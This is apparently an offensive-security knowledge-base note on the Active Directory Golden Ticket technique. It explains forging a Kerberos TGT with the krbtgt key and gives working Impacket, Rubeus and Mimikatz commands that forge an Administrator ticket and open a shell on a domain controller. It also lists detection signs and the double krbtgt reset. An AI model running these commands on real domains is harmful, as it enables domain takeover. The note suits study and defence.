---
note_id: AD-6-07
title: "Golden ticket"
type: technique
phase: persist
mitre: [T1558.001]
impact_tier: tier-0
state_modifying: false
tools: [mimikatz, rubeus]
canvas_node_id: 8fd3d7602128
tags: [active-directory, technique, phase/persist, mitre/T1558.001, tier-0]
---

# Golden ticket

**MITRE:** `T1558.001`  |  **Phase:** `persist`  |  **Tools:** `mimikatz`, `rubeus`
> **Detection:** A 4769 with no matching 4768; a TGT lifetime outside domain policy.

---

### Affected object / attribute
**`krbtgt` account** key (NT hash or AES).

### Concept (deep)
Forge a **TGT** with the `krbtgt` key: any user, any group, any lifetime. Survives resets of other accounts; only a **double krbtgt reset** invalidates it.

### Exhaustive commands
```bash
# ── Impacket ticketer ────────────────────────────────────────────────
impacket-ticketer -nthash <krbtgt> -domain-sid S-1-5-21-X \
  -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@dc01.corp.local

# ── Rubeus (AES256 preferred) ────────────────────────────────────────
Rubeus.exe golden /aes256:<key> /user:Administrator \
  /domain:corp.local /sid:S-1-5-21-X /ptt

# ── Mimikatz ─────────────────────────────────────────────────────────
kerberos::golden /user:Administrator /domain:corp.local \
  /sid:S-1-5-21-X /krbtgt:<hash> /ptt
```

### Detection
**4769 without 4768**; TGT lifetime > domain policy; `krbtgt` password age anomaly; rotate **twice**.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[DCSync]] *(krbtgt hash)*
- **Downstream / Next Steps:** [[M6 - Domain Dominance]] *(forged TGT)*
- **Related Concepts:** [[Diamond ticket]], [[Silver ticket]], [[DCSync]], [[SID history injection]]
- **Tools Used:** [[mimikatz]], [[Rubeus]]
- **Visual Map:** [[AD.canvas]]
